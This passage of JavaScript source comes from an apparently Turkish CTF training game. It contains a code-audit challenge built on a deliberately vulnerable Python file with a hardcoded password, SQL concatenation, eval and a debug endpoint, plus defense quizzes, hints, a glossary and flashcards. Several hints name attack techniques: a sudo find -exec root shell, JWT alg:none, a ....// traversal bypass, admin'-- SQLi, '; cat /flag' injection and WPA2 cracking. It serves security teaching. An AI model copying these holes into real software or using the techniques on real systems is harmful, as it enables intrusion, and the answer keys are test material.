      objectives:['Kaynağı oku','4 açıklı satırı tespit et','Denetimi tamamla ve flag\'i al'],
      hints:[
        'cat /kaynak/auth.py — satır numaralarıyla oku. grep -n "PASSWORD\\|SELECT\\|eval\\|debug" /kaynak/auth.py',
        '🔍 Audit paneli: açıklı olduğunu düşündüğün satırlara dokun. 4 doğru işaret, yanlış işaret yok.',
        'Hardcoded PASSWORD (satır 7), SQL birleştirme (12), eval (18), debug endpoint (25). Doğru denetim → /audit_flag.txt.'
      ],
      solution:`
<h4>Adım adım</h4>
<pre class="code">cat /kaynak/auth.py
grep -n "PASSWORD\\|SELECT\\|eval\\|debug" /kaynak/auth.py
# Audit panelinde 4 satiri isaretle → dogrula
cat /audit_flag.txt</pre>
<h4>Dört bulgu</h4>
<p><b>Satır 7 — hardcoded sır:</b> parola kaynakta; repo sızarsa parola sızar. <b>Satır 12 — SQL birleştirme:</b> girdi sorguya ekleniyor → SQLi. <b>Satır 18 — eval:</b> kullanıcı girdisi kod olarak çalışıyor → RCE. <b>Satır 25 — debug endpoint:</b> yayında iç bilgi sızdırıyor.</p>
<div class="co co-info"><b>SAVUNMA</b>Sırlar: env/secret manager. SQL: parametreli sorgu. eval: asla (ast.literal_eval bile dikkat). Debug: prod'da kapalı, bayrakla kontrol.</div>
<h4>Gerçek hayatta</h4>
<p>SAST araçları (Semgrep, Bandit, SonarQube) bu desenleri otomatik yakalar — ama manuel audit bağlamı görür. Bounty'de kaynak sızıntısı + audit zinciri kritiktir.</p>`,
      setup(E){
        const src=[
          '# auth.py — yayin oncesi denetim',
          'import sqlite3, os',
          '',
          'DB = sqlite3.connect("app.db")',
          '',
          '# --- kimlik dogrulama ---',
          'PASSWORD = "KaraKutu!2026"   # hardcoded sir!',
          '',
          'def giris(user, pw):',
          '    if pw != PASSWORD: return False',
          '    # girdi sorguya birlestiriliyor:',
          '    q = "SELECT * FROM users WHERE user=\'" + user + "\'"',
          '    return DB.execute(q).fetchone()',
          '',
          'def hesapla(ifade):',
          '    # kullanici girdisi kod olarak calisiyor:',
          '    return eval(ifade)',
          '',
          'def profil(req):',
          '    return {"ok": True}',
          '',
          '# --- debug ---',
          '@app.route("/debug")',
          'def debug(): return {"env": dict(os.environ), "db": "app.db"}',
          '',
          '# normal endpoint',
          '@app.route("/saglik")',
          'def saglik(): return "ok"'
        ];
        E.file('/kaynak/auth.py',src.join('\n'));
        E.set('audit',{file:'/kaynak/auth.py',vulnLines:[7,12,18,25],flag:E.flag,why:{
          7:'Hardcoded parola — kaynak/repo sızıntısında sır ele geçer. Secret manager kullan.',
          12:'SQL birleştirme — SQL Injection. Parametreli sorgu (?) kullan.',
          18:'eval(girdi) — uzaktan kod çalıştırma (RCE). Asla kullanıcı girdisini eval\'leme.',
          25:'Debug endpoint yayında — ortam değişkenleri ve iç yapı sızıyor. Prod\'da kapat.'
        }});
      }}
  ]
});

/* ---- mevcut bölümlere ileri seviye etiketleri + c3q3 spektrogram ---- */
(function(){
  const c8=CHAPTERS.find(c=>c.id==='c8');
  if(c8){ c8.sub='Çekirdek müfredat finali — sonra ileri seviye'; }
  const c3=CHAPTERS.find(c=>c.id==='c3');
  const q=c3&&c3.challenges.find(x=>x.id==='c3q3');
  if(q){ const orig=q.setup; q.setup=function(E){ orig(E);
    E.file('/sinyal.wav','RIFF....WAVE....fmt ....data....',{magic:'wav',spectro:{morse:E.enc.morseE(E.flag),label:'SIBER{mors_ustasi}'}});
  }; }
})();

/* ---- her görev için: savunma sorusu (Blue Team bonusu), beceri etiketi, rehber modu ipuçları ---- */
const DEFENSE={
  c1q1:{q:'Gizli dosya avını zorlaştırmak için en iyi savunma?',o:['Dosya adını uzatmak','Hassas veriyi gizli dosyada TUTMAMAK + erişim izinleri','Nokta önekini kaldırmak','Dosyayı şifrelemek ve anahtarı yanına koymak'],a:1,w:'Gizlilik güvenlik değildir. Hassas veri doğru izinlerle (chmod 600) ve mümkünse şifreli saklanır; anahtar ayrı yerde.'},
  c1q2:{q:'Sunucuda flag/anahtar taramasını zorlaştıran savunma?',o:['grep\'i yasaklamak','Sırları dosyada tutmamak (secret manager) +en az yetki','Dosya sayısını artırmak','Logları silmek'],a:1,w:'Sırlar secret manager\'da (Vault, KMS) durur; dosya sistemi taraması sonuç vermez.en az yetki ilkesi.'},
  c1q3:{q:'Loglara flag/sır sızmasını önlemenin yolu?',o:['Log seviyesini DEBUG yapmak','Log maskeleme + sır içeren alanları loglamama','Logları sıkıştırmak','Logları gizli dosyaya yazmak'],a:1,w:'PII/sır maskeleme ve yapılandırılmış loglama: hassas alanlar hiç yazılmaz. DEBUG prod\'da kapalı.'},
  c2q1:{q:'Sezar gibi zayıf şifrelerin modern karşılığı olarak ne kullanılmalı?',o:['ROT26','AES-256 (GCM) + rastgele anahtar yönetimi','Daha uzun Sezar','Base64'],a:1,w:'Modern simetrik şifreleme + KMS ile anahtar yönetimi. Klasik şifreler eğitim içindir, üretim için değil.'},
  c2q2:{q:'Katmanlı kodlamayı "güvenlik" sanan geliştiriciye öneri?',o:['Katman sayısını artır','Kodlama gizlilik sağlamaz; gerçek şifreleme + anahtar yönetimi kullan','Ters sırayla kodla','Sadece hex kullan'],a:1,w:'Encoding ≠ encryption. Base64/Atbash anahtarsızdır; gizlilik için authenticated encryption gerekir.'},
  c2q3:{q:'XOR ile "şifreleme" yapan sisteme en doğru eleştiri?',o:['XOR yavaş','Tek bayt anahtar 256 denemede kırılır; anahtar uzunluğu/rastgeleliği yok','XOR patentsiz','Hex kullanmıyor'],a:1,w:'Anahtar uzayı küçük + bilinen plaintext = anında kırılır. One-time pad istisnası: anahtar mesaj kadar uzun, rastgele, tek kullanımlık.'},
  c3q1:{q:'Çok katmanlı kodlama zincirine karşı en iyi savunma?',o:['Katman eklemek','Sırrı kodlama yerine erişim kontrolüyle korumak','Zinciri ters çevirmek','Binary kullanmak'],a:1,w:'Katmanlar security-by-obscurity\'dir. Doğru savunma: erişim kontrolü + gerçek kripto.'},
  c3q2:{q:'Uzantıya güvenen dosya işleme sistemini sağlamlaştır?',o:['Uzantı listesini uzat','İçerik/imza doğrulaması + MIME sniffing + izinli tür listesi','Dosya adını hashle','Boyutu küçült'],a:1,w:'Sunucu dosyayı içeriğiyle doğrulamalı (magic bytes), beyaz liste türler, yüklenen dosya çalıştırılmamalı.'},
  c3q3:{q:'Ses/sinyal içine veri gizlemeye karşı tespit yaklaşımı?',o:['Kulakla dinlemek','Spektrogram/istatistiksel analiz + steganaliz araçları','Ses dosyalarını yasaklamak','Frekansı artırmak'],a:1,w:'Steganaliz: spektrogram, LSB istatistikleri, chi-square. Görsel analiz bu görevdeki panelin profesyonel halidir.'},
  c4q1:{q:'Kaynak kodda sır sızıntısını önleme?',o:['Yorumları şifrelemek','CI\'da secret taraması + yorum/TODO hijyeni + sırları vault\'ta tutmak','Kaynağı küçültmek','HTML\'yi gizlemek'],a:1,w:'gitleaks/trufflehog CI\'da çalışır; sırlar koda hiç girmez. Yorumlar da taranır.'},
  c4q2:{q:'Çerez tabanlı yetki açığının kalıcı çözümü?',o:['Çerezi uzatmak','Sunucu tarafı oturum + imzalı/HttpOnly/Secure çerez, yetki sunucuda','Çerez adını değiştirmek','JavaScript ile kontrol'],a:1,w:'Yetki kararı sunucuda; çerez sadece imzalı oturum kimliği taşır. İstemci verisine güvenilmez.'},
  c4q3:{q:'Yedek dosyası sızıntısını önleme?',o:['.bak adını değiştirmek','Web kökünde yedek tutmama + sunucu kuralı + CI temizliği','Yedeği şifrelemek ve anahtarı yanına koymak','Dizini gizlemek'],a:1,w:'Yedekler web kökü dışında; sunucu .bak/.old/.swp servis etmez; hardcoded sır yerine secret manager.'},
  c5q1:{q:'LSB stegosuna karşı kurumsal yaklaşım?',o:['Tüm PNG\'leri silmek','Şüpheli dosyalarda steganaliz + yeniden kodlama (re-encode) ile LSB temizleme','Dosya boyutu limiti','Uzantı kontrolü'],a:1,w:'Re-encoding LSB\'yi bozar; DLP/steganaliz şüpheli içeriği tarar. Tam tespit zordur, katmanlı savunma gerekir.'},
  c5q2:{q:'PNG+ZIP poliglot yüklemelerini engelleme?',o:['Sadece uzantıya bakmak','İçerik doğrulama + arşiv taraması (binwalk benzeri) + yeniden kodlama','Boyut limiti tek başına','ZIP yasaklamak'],a:1,w:'Yüklenen dosya imza+derinlik taramasından geçer; görseller re-encode edilir; arşivler ayrı işlenir.'},
  c5q3:{q:'EXIF mahremiyet sızıntısını önleme?',o:['Fotoğrafı küçültmek','Yüklemede EXIF temizleme (GPS/kamera) + parola ipucu koymama','Kamera değiştirmek','Tarihi silmek'],a:1,w:'Sosyal platformlar EXIF strip eder; kurumsal sistem de etmeli. Parola metadata\'da durmaz.'},
  c6q1:{q:'Açık metin protokol sızıntısının çözümü?',o:['Daha hızlı ağ','TLS/SSH/SFTP zorunlu + HSTS + iç ağda bile şifreleme','Port değiştirmek','Loglamayı kapatmak'],a:1,w:'FTP/Telnet/HTTP yerine SFTP/SSH/HTTPS. Şifresiz trafik = okunabilir trafik; sıfır güven iç ağda da geçerli.'},
  c6q2:{q:'Unutulmuş yönetim panelini önleme?',o:['Paneli 8080\'den 8081\'e taşımak','Varlık envanteri + düzenli port taraması + paneli VPN/SSO arkasına alma','Portu gizlemek','Banner silmek'],a:1,w:'Gölge IT envanteri ve sürekli tarama; yönetim yüzeyleri ağ segmentasyonu + kimlik doğrulama arkasında.'},
  c6q3:{q:'OSINT zincirini kırmak için en etkili adım?',o:['WHOIS gizlemek tek başına','Dijital ayak izi hijyeni: tutarlı takma ad ayrımı, paste/repo taraması, sır iptali','Sosyal medyayı silmek','E-postayı değiştirmek'],a:1,w:'Kurumsal OSINT izleme + çalışan farkındalığı; sızan anahtar rotate edilir. Zincirin bir halkasını kırmak yeter.'},
  c7q1:{q:'Binary\'ye gömülü sırrı önleme?',o:['strings\'i engellemek','Sırları gömme: secure enclave/keystore + sunucu tarafı doğrulama','Binary\'yi büyütmek','Şifreyi bölmek'],a:1,w:'Hardcoded sır tersine mühendislikle çıkar. Mobilde keystore, sunucuda secret manager; istemciye sır verilmez.'},
  c7q2:{q:'XOR tabanlı doğrulamayı sağlamlaştırma?',o:['Anahtarı 0x13 yerine 0x42 yapmak','Doğrulamayı sunucuda yapmak + sabit-zamanlı karşılaştırma + gerçek kripto','Kodu obfuscate etmek','Hex yerine binary'],a:1,w:'İstemci doğrulaması atlatılabilir; sır istemcide durmaz. Obfuscation güvenlik değildir.'},
  c7q3:{q:'Buffer overflow\'a karşı derleyici/OS mitigasyonları?',o:['Daha büyük tampon','Stack canary + NX/DEP + ASLR + güvenli fonksiyonlar (fgets)', 'Daha hızlı CPU','Fonksiyon adını değiştirmek'],a:1,w:'checksec ile doğrulanır: canary taşmayı yakalar, NX stack\'te kod çalıştırmaz, ASLR adresleri rastgeleler. Kalıcı çözüm: sınır kontrollü fonksiyonlar.'},
  c8q1:{q:'Zincirleme saldırıyı tek noktada kırmanın en ucuz yolu?',o:['Her halkaya exploit yazmak','Sır yönetimi: EXIF/kod/yorumda anahtar tutmamak + erişim kontrolü','Zinciri uzatmak','Dosya adlarını rastgele yapmak'],a:1,w:'Zincirin en zayıf halkası genelde sırdır. Anahtarlar vault\'ta; metadata/yorum temizliği CI\'da.'},
  c9q1:{q:'sudo/SUID/cron yetki yükseltmesini kapatma?',o:['sudo\'yu kaldırmak','sudoers kısıtlama + SUID envanteri + cron betik izinleri (root:root 755)', 'Parolayı uzatmak','find\'ı silmek'],a:1,w:'NOPASSWD verme, gereksiz SUID kaldır, cron betikleri yalnızca root yazsın. LinPEAS düzenli çalıştır.'},
  c9q2:{q:'Pivot/yana hareketi zorlaştırma?',o:['SSH\'ı kapatmak','Ağ segmentasyonu + anahtar rotasyonu + sıçrama hostları + SMB anonim kapat', 'Port değiştirmek','Not dosyalarını silmek'],a:1,w:'Mikrosegmentasyon, kısa ömürlü sertifikalar (SSH CA), paylaşımlarda kimlik doğrulama. Anahtar ele geçse bile erişim sınırlı.'},
  c9q3:{q:'Hash sızıntısında hasarı azaltma?',o:['MD5\'i SHA1 yapmak','bcrypt/argon2 + benzersiz salt + parola politikası + MFA','Hash\'i gizlemek','Sözlüğü yasaklamak'],a:1,w:'Yavaş, saltlı hash fonksiyonları kırma maliyetini katlar; MFA ele geçen parolayı etkisiz kılar.'},
  c9q4:{q:'WPA2 sözlük saldırısına karşı en güçlü önlem?',o:['SSID gizlemek','Uzun rastgele PSK (20+ karakter) veya WPA3-SAE + MAC filtreleme tek başına yetmez','Kanal değiştirmek','Gücü düşürmek'],a:1,w:'WPA3-SAE offline sözlüğü engeller; WPA2\'de uzun rastgele PSK pratik korumadır. SSID gizleme güvenlik değildir.'},
  c10q1:{q:'IDOR\'un kalıcı çözümü?',o:['UUID kullanmak tek başına','Her nesne erişiminde sahiplik/yetki kontrolü (BOLA) + otomatik test','ID\'yi gizlemek','Rate limit'],a:1,w:'Authorization nesne düzeyinde sunucuda doğrulanır; UUID tahmini zorlaştırır ama kontrol şart. BOLA testleri CI\'a.'},
  c10q2:{q:'Mass assignment + JWT açığını kapatma?',o:['Alan adlarını değiştirmek','Alan beyaz listesi + JWT imza doğrulama + alg:none reddi + rol sunucuda atanır','Token\'ı uzatmak','HTTPS yeterli'],a:1,w:'Model binding whitelist, imza zorunlu, alg allowlist, yetki alanları istemciden kabul edilmez.'},
  c10q3:{q:'Path traversal\'ı kalıcı çözme?',o:['Daha çok kara liste','Beyaz liste dosya adları + canonical path doğrulaması (kök altında mı?)','URL kodlama','Filtreyi iki kez çalıştırmak'],a:1,w:'Kara liste her zaman atlatılır. İzinli adlar sabit; resolve edilmiş yol kök dizin altında doğrulanır.'},
  c10q4:{q:'Enjeksiyon üçlüsünün ortak savunması?',o:['Girdi uzunluğu limiti','Veri/kod ayrımı: parametreli sorgu, çıktı kodlama+CSP, shell\'e girdi sokmama','WAF tek başına','Kara liste kelimeler'],a:1,w:'Kök neden veri ile kodun karışması. Her bağlamın kendi güvenli API\'si kullanılır; WAF yardımcı katmandır.'},
  c11q1:{q:'APK\'da sır sızıntısını önleme?',o:['ProGuard yeterli','Sırları sunucuda tut + kısa ömürlü token + exported bileşenlere permission', 'strings.xml şifrelemek','APK boyutunu büyütmek'],a:1,w:'İstemciye kalıcı sır verilmez; exported=false veya imza/permission koruması. MobSF CI\'da.'},
  c11q2:{q:'Git geçmişine anahtar sızdıysa doğru sıra?',o:['Commit\'i sil, bitti','Anahtarı İPTAL ET (rotate) → geçmişi temizle (BFG) → secret scanning aç','Repo\'yu private yap, bitti','README\'ye uyarı yaz'],a:1,w:'Rotate ilk ve şart: her klon geçmişin kopyası. Geçmiş temizliği ancak iptalle birlikte anlamlı.'},
  c12q1:{q:'Oltalamaya karşı katmanlı savunma?',o:['Sadece kullanıcı eğitimi','SPF/DKIM/DMARC reject + gateway filtre + link rewrite + eğitim + IOC blok','E-postayı kapatmak','Konu satırı filtresi'],a:1,w:'Teknik kontroller + insan katmanı birlikte. DMARC p=reject taklit alan adı e-postasını reddeder.'},
  c12q2:{q:'YARA kuralını yayına almadan önce şart olan?',o:['Kuralı uzun yazmak','Zararlı+temiz test setinde doğrulama (yanlış pozitif ölçümü)','Hex desen kullanmak','Kural adını değiştirmek'],a:1,w:'Test seti olmadan kural yayına alınmaz; yanlış pozitif SOC yükü ve alarm yorgunluğu üretir.'},
  c12q3:{q:'Kod denetimini sürdürülebilir kılma?',o:['Yılda bir manuel okuma','SAST (Semgrep/Bandit) CI\'da + manuel kritik yol denetimi + secret scanning','Kod yazmayı azaltmak','Sadece lint'],a:1,w:'Otomatik tarama her PR\'da; insan bağlamı ve kritik akışı denetler. Katmanlı güvence.'}
};
const TAGS={
  c1q1:['terminal'],c1q2:['terminal'],c1q3:['terminal'],
  c2q1:['kripto'],c2q2:['kripto'],c2q3:['kripto'],
  c3q1:['kripto'],c3q2:['stego','terminal'],c3q3:['kripto','stego'],
  c4q1:['web'],c4q2:['web'],c4q3:['web'],
  c5q1:['stego'],c5q2:['stego'],c5q3:['stego'],
  c6q1:['ag'],c6q2:['ag','web'],c6q3:['ag'],
  c7q1:['terminal','kripto'],c7q2:['kripto'],c7q3:['pwn'],
  c8q1:['web','stego','kripto'],
  c9q1:['red'],c9q2:['red','ag'],c9q3:['red','kripto'],c9q4:['red','ag'],
  c10q1:['web','red'],c10q2:['web','red'],c10q3:['web','red'],c10q4:['web','red'],
  c11q1:['mobil','red'],c11q2:['mobil','terminal'],
  c12q1:['blue','ag'],c12q2:['blue'],c12q3:['blue','web']
};
const GUIDE={
  c1q1:['Keşif her zaman ls ile başlar. Ama görünen liste TAM liste değildir — UNIX\'te bir saklama geleneği var.',' Nokta öneki = gizli. ls -a bu geleneği görünür kılar. Klasöre cd ile gir.','cat okur, submit gönderir. Flag biçimini biliyorsun: SIBER{...}.'],
  c1q2:['Çok dosya = tek tek okuma. Desen biliyorsan araç seni tarar.','grep deseni arar; -r alt klasörlere iner. Desen: flag biçiminin kendisi.','Çıkan satır dosya:satır biçimindedir. cat ile doğrula, submit et.'],
  c1q3:['Önce boyutu ölç (wc -l), sonra biçimi gör (head). Gürültüde desen ara.','cat | grep: oku → süz. UNIX felsefesi: küçük araçlar zincirlenir.','Aynı işi grep SIBER dosya da yapar. Boru hattı esneklik katar.'],
  c2q1:['Yapı korunuyor ({}, _), harfler dönmüş → kaydırma şifresi. Anahtar uzayı kaç?','25 anahtar bedava. caesar -b hepsini dener, SIBER\'liyi işaretler.','Doğru kaydırmayı bulunca ters yönde uygula: -n negatif.'],
  c2q2:['Dış katmanın karakter setine bak: A-Z a-z 0-9 + / ve sonda = → ne olabilir?','Zarfı aç (base64 -d), mektuba bak: harfler anlamsız ama yapı duruyor → ayna.','Çözme sırası şifreleme sırasının TERSİ. Boru hattıyla zincirle.'],
  c2q3:['Hex dosya + tek bayt anahtar = 256 olasılık. Kaba kuvvet burada bedava.','xor -b okunabilir sonuçları süzer; SIBER içeren ★.','Bilinen plaintext kestirmesi: ilk bayt ⊕ \'S\' = anahtar.'],
  c3q1:['Her katmanda aynı soru: karakter seti ne? Uzunluk ne? Sonda ne var?','Çöz → çıktıya YENİDEN bak. Katman bitince yenisi gelir.','Üç tur: b64 → hex → b64. Boru hattı üçünü birleştirir.'],
  c3q2:['Uzantı iddia, imza kanıt. file ne diyor? xxd ile gözle doğrula.','Tür PNG ama uzantı PDF → append stego adayı. strings ucuz kontrol.','Dosya sonuna eklenmiş metin strings ile çıkar.'],
  c3q3:['. ve - → mors. Anahtar dosyası alfabeyi verir.','morse -d tabloyu kullanır; { } özel işaretli.','Ses dosyası varsa Spektrum paneli morsu GÖZLE okutur.'],
  c4q1:['Web\'de ilk refleks: kaynağa bak. Tarayıcı yorumları göstermez ama indirir.','curl ham HTML verir; grep SIBER süzer.','DEBUG/TODO yorumları geliştirici notudur — sır orada kalır.'],
  c4q2:['robots.txt "girilmez" listesi = gizli yol haritası.','403 sebebini söylerse oku: çerez istemcide durur.','İstemcideki her şey değiştirilebilir: -b ile ez.'],
  c4q3:['Kaynak yorumu ipucu taşır: eski sürüm dosya adı.',' .bak PHP olarak ÇALIŞMAZ, düz metin İNER.','Hardcoded kimlik bilgisi POST ile kullanılır.'],
  c5q1:['Ucuzdan pahalıya: file → strings → binwalk → zsteg.','strings not bulursa notu OKU — araç işaret eder.','LSB bit düzlemidir; zsteg tarar.'],
  c5q2:['Boyut şüpheliyse imza tara: binwalk.','PK imzası PNG içinde = gömülü ZIP. -e çıkarır.','Çıkan dosyaya YENİDEN file/strings uygula.'],
  c5q3:['Metadata ucuz kontroldür: exiftool.','Comment alanı parola taşır — ipucu avı.','steghide extract -p parola dosya.'],
  c6q1:['PCAP önce genel bakış: hangi protokoller?','Açık metin protokoller okunur: HTTP/FTP. -Y ile süz.','POST gövdesi ve USER/PASS altın madeni.'],
  c6q2:['nmap kapıları çalar; her port bir yüzey.','Alternatif portlar (8080) unutulmuş panel evidir.','Doğru kapıyı curl ile çal.'],
  c6q3:['WHOIS kayıt bilgisi verir; e-posta kullanıcı adı taşır.','Bir bulgu diğerine kapı açar: pivot zinciri.','Paste blob\'unu tanı: karakter seti → çözücü.'],
  c7q1:['Binary konuşur: strings en ucuz reverse aracı.','Aday şifreler arasında decoy var; doğru olanı dene.','./program <şifre> doğrular, flag verir.'],
  c7q2:['Kodu oku: doğrulama fonksiyonu ne yapıyor?','XOR kendi tersidir: aynı anahtar şifreliyi çözer.','enc.hex hazır; xor -k ile tersine çevir.'],
  c7q3:['Tampon 64 bayt; fazlası RBP ve dönüş adresini ezer.','Offset = 64 + 8 = 72. Uzun girdiyle EIP kontrolünü kanıtla.','--payload 72 dönüş adresini kazan() yapar. Stack panelinde canlı izle.'],
  c8q1:['Beş halka: web → kodlama → dosya → stego → kripto. Not tut.','Her halkanın çıktısı sonrakinin girdisi. Tıkanırsan geri dön.','EXIF anahtarı XOR ile birleşir: xor -k <exif anahtarı>.'],
  c9q1:['Yetki yüzeyi üçlüsü: sudo -l, SUID taraması, cron. Önce keşif.','NOPASSWD find + -exec = root shell. SUID python3 + setuid(0) de olur.','Root olduktan sonra /root/flag.txt. Cron yolunda wait ile bekle.'],
  c9q2:['Pivot noktası iç ağa bakar: netstat + ls -a + notlar.','.ssh/id_rsa parolasız geçişin anahtarıdır.','ssh -i ile atla; SMB anonim ise -N ile listele, get ile indir.'],
  c9q3:['Hash türünü tanı: uzunluk + karakter seti (hashid).','Sözlük saldırısı tahmin doğrular: john --wordlist.','Kırılan parola şifreli arşivin anahtarı: unzip -p.'],
  c9q4:['Handshake için bağlı istemci şart: airodump tablosunda "(istemci var)".','Dinle + bekle (sessiz) veya deauth (gürültülü). --write ile kaydet.','Çevrimdışı kır: aircrack-ng -w. Ağ\'a dokunmaz, iz bırakmaz.'],
  c10q1:['Authentication ≠ authorization. Giriş geçerli ama nesne sahipliği?','ID sıralıysa tahmin edilebilir: 1042 → 1.','Yanıt farkını karşılaştır: admin profili flag taşır.'],
  c10q2:['Kayıt JSON\'u modele doğrudan yazılıyor olabilir: alan ekle.','JWT payload şifreli DEĞİL; imza doğrulanmıyorsa değiştirilebilir.','alg:none + role:admin veya isAdmin:true — iki yol, tek zincir.'],
  c10q3:['Filtre neyi siliyor? ../ tek geçişte silinir.','....// içinden ../ silinince ../ KALIR.','Hedef /etc/passwd; bayt değil yol canonicalization meselesi.'],
  c10q4:['Girdi sorguya nasıl ekleniyor? Hata mesajı sorguyu gösterir.','-- yorumdur: parola koşulunu keser.','XSS ve cmd injection panelde; SQLi terminalde flag verir.'],
  c11q1:['APK = ZIP. apktool kaynakları çözer.','Manifest bileşen haritası: exported=true dışarı açık kapı.','strings.xml düz metin: anahtar orada unutulur.'],
  c11q2:['Git silmez, biriktirir. "Kaldırıldı" commit\'i şüpheli.','git show diff: - satırı SİLİNEN değerdir.','Silinen anahtar commit\'te yaşar; rotate edilmediyse hâlâ geçerli.'],
  c12q1:['Başlık kanıttır: SPF/DKIM/Return-Path üçlüsü.','Tek gösterge yanıltır; zincir kur: alan adı + link + dil.','Taklit alan adı benzer ama farklı sahiplik.'],
  c12q2:['Örnekleri strings ile oku; ortak ÖZGÜN desenleri bul.','Kombinasyon (and) yanlış pozitifi düşürür.','Test seti: 2 zararlı yakalanmalı, 3 temiz ıskalanmalı.'],
  c12q3:['Kırmızı bayraklar: hardcoded sır, SQL birleştirme, eval, debug.','grep -n ile aday satırları bul; bağlamı oku.','Audit panelinde satırları işaretle; yanlış işaret sayılmaz.']
};

/* ---- yeni rozetler & sözlük ---- */
ACHIEVEMENTS.push(
  {id:'red1',icon:'🥷',name:'Kırmızı Takım',desc:'Yetki yükseltme görevini tamamla.'},
  {id:'bounty1',icon:'🐛',name:'Bounty Avcısı',desc:'Bir Bug Bounty görevini tamamla.'},
  {id:'mobile1',icon:'📱',name:'Mobil Analist',desc:'APK veya Git görevini tamamla.'},
  {id:'blue1',icon:'🛡️',name:'Mavi Kalkan',desc:'Bir Blue Team görevini tamamla.'},
  {id:'stealth',icon:'🤫',name:'Hayalet',desc:'Bir Red Team görevini %30 alarm altında çöz.'},
  {id:'hash1',icon:'🔓',name:'Hash Kırıcı',desc:'john/hashcat ile hash kır.'},
  {id:'wifi1',icon:'📶',name:'Handshake Avcısı',desc:'WPA2 handshake yakala ve kır.'},
  {id:'boss1',icon:'⚔️',name:'Düello Şampiyonu',desc:'Saldırgan vs Savunmacı düellosunu kazan.'},
  {id:'daily7',icon:'📅',name:'Haftalık Seri',desc:'7 gün üst üste günlük görev çöz.'},
  {id:'cards50',icon:'🃏',name:'Ezber Ustası',desc:'50 flashcard tekrarı tamamla.'},
  {id:'ir1',icon:'🚨',name:'İlk Müdahale',desc:'Olay Müdahale senaryosunu tamamla.'},
  {id:'builder1',icon:'🛠️',name:'Mimar',desc:'Kendi görevini tasarla ve çöz.'},
  {id:'tour1',icon:'🎓',name:'İlk 5 Dakika',desc:'Etkileşimli başlangıç eğitimini bitir.'},
  {id:'writeup1',icon:'📝',name:'Yazar',desc:'İlk write-up\'ını üret.'},
  {id:'defense10',icon:'🧱',name:'Savunma Ustası',desc:'10 "Açığı Kapat" bonus sorusu yanıtla.'},
  {id:'alladv',icon:'👑',name:'İleri Seviye Efsane',desc:'9-12. bölümlerin tümünü tamamla.'}
);
GLOSSARY.push(
 ['SUID','Dosyayı sahibinin yetkisiyle çalıştıran bit (4755). Root sahibi + SUID = yetki yükseltme adayı.'],
 ['sudo -l','İzinli root komutlarını listeler. NOPASSWD satırları altın değerinde.'],
 ['GTFOBins','SUID/sudo ile kötüye kullanılabilecek meşru ikililerin kataloğu.'],
 ['Cron job','Zamanlanmış görev. Yazılabilir root betiği = root olma yolu.'],
 ['Pivot','Ele geçen makineyi iç ağa sıçrama noktası olarak kullanma.'],
 ['Lateral Movement','Yanal hareket: ağ içinde makineden makineye ilerleme (MITRE TA0008).'],
 ['IDS/IPS','Saldırı tespit/önleme sistemi. Gürültülü komutlar alarm üretir.'],
 ['Salt','Hash\'e eklenen rastgele veri; aynı parolayı farklı hash yapar, hazır tabloları çökertir.'],
 ['NTLM','Windows parola hash\'i: tuzsuz MD4(UTF16LE). Ele geçmesi kolay, kırması hızlı.'],
 ['rockyou','2009 sızıntısından 14M satırlık parola sözlüğü; hâlâ en etkili wordlist.'],
 ['WPA2 Handshake','4-Way Handshake: PSK doğrulaması taşır; yakalanınca çevrimdışı sözlük saldırısı mümkün.'],
 ['deauth','İstemciyi ağdan düşürme paketi. Handshake yakalatır ama gürültülüdür.'],
 ['IDOR','Insecure Direct Object Reference: nesne IDsi değiştirilince yetki kontrolü yapılmaması (BOLA).'],
 ['Mass Assignment','İstemcinin JSON ile yetki alanı (isAdmin) belirleyebilmesi.'],
 ['JWT','header.payload.imza — payload şifreli DEĞİL, güven imzadadır.'],
 ['alg:none','JWT imza algoritmasını "none" yapıp imza kontrolünü atlatma saldırısı.'],
 ['Path Traversal','../../ ile kök dizin dışına kaçma. ....// tek geçişli filtreyi atlatır.'],
 ['SQLi','Girdiyle SQL mantığını bozma. admin\'-- parola koşulunu yorum yapar.'],
 ['XSS','Girdinin HTML/JS olarak çalışması. Savunma: çıktı kodlama + CSP.'],
 ['Command Injection','Girdinin shell komutuna eklenmesi: ; cat /flag.'],
 ['Burp Repeater','İsteği yakala-değiştir-tekrar gönder; yanıt farkını karşılaştır.'],
 ['APK','Android uygulama paketi = ZIP. Manifest + strings.xml + dex.'],
 ['exported=true','Android bileşeninin dış uygulamalardan çağrılabilir olması.'],
 ['apktool / jadx','APK kaynaklarını çözen / Java\'ya decompile eden araçlar.'],
 ['git show','Bir commit\'in tam diff\'i. Silinen sırlar geçmişte yaşar.'],
 ['YARA','Dosyaları içerik desenleriyle sınıflandıran kural dili.'],
 ['SPF/DKIM/DMARC','E-posta gönderen doğrulama üçlüsü. fail = taklit sinyali.'],
 ['Phishing','Oltalama: aciliyet + taklit alan adı + sahte link.'],
 ['SOC','Güvenlik Operasyon Merkezi: izle, tespit et, müdahale et.'],
 ['IoC','Indicator of Compromise: ele geçirme göstergesi (IP, hash, alan adı).'],
 ['MITRE ATT&CK','Saldırgan taktik/tekniklerinin ortak bilgi tabanı.'],
 ['Canary / NX / ASLR','Stack taşması mitigasyonları: yakala / çalıştırma / rastgeleleştir.'],
 ['ret2win','Dönüş adresini kazan() fonksiyonuna yönlendirme.'],
 ['Write-up','Çözüm yolunun yazılı anlatımı: metodoloji + komutlar + neden.']
);

/* ---- hızlı ezber kartları (Aralıklı Tekrar) ---- */
const FLASHCARDS=[
 {id:'f01',f:'CTF\'te flag nedir?',b:'Görevde gizlenmiş hedef metin. Bizim biçim: SIBER{...}. Bul → submit.',t:'terminal'},
 {id:'f02',f:'Gizli dosyaları hangi komut gösterir?',b:'ls -a — nokta önekli girdiler normal listede görünmez.',t:'terminal'},
 {id:'f03',f:'cat dosya | grep SIBER ne yapar?',b:'Boru hattı: cat okur, grep SIBER geçen satırları süzer.',t:'terminal'},
 {id:'f04',f:'grep -r ne işe yarar?',b:'Özyinelemeli arama: dizin + alt klasörlerdeki tüm dosyalarda desen arar.',t:'terminal'},
 {id:'f05',f:'file komutu neye bakar?',b:'Uzantıya değil içerikteki imza baytlarına (magic bytes).',t:'terminal'},
 {id:'f06',f:'strings ne çıkarır?',b:'İkili verideki 4+ karakterlik okunabilir metin dizileri. En ucuz kontrol.',t:'terminal'},
 {id:'f07',f:'Base64 tanıma işaretleri?',b:'A-Z a-z 0-9 + / karakter seti, uzunluk 4\'ün katı, sonda = dolgusu.',t:'kripto'},
 {id:'f08',f:'Hex tanıma işaretleri?',b:'Sadece 0-9 a-f, çift uzunluk. Her bayt iki hane.',t:'kripto'},
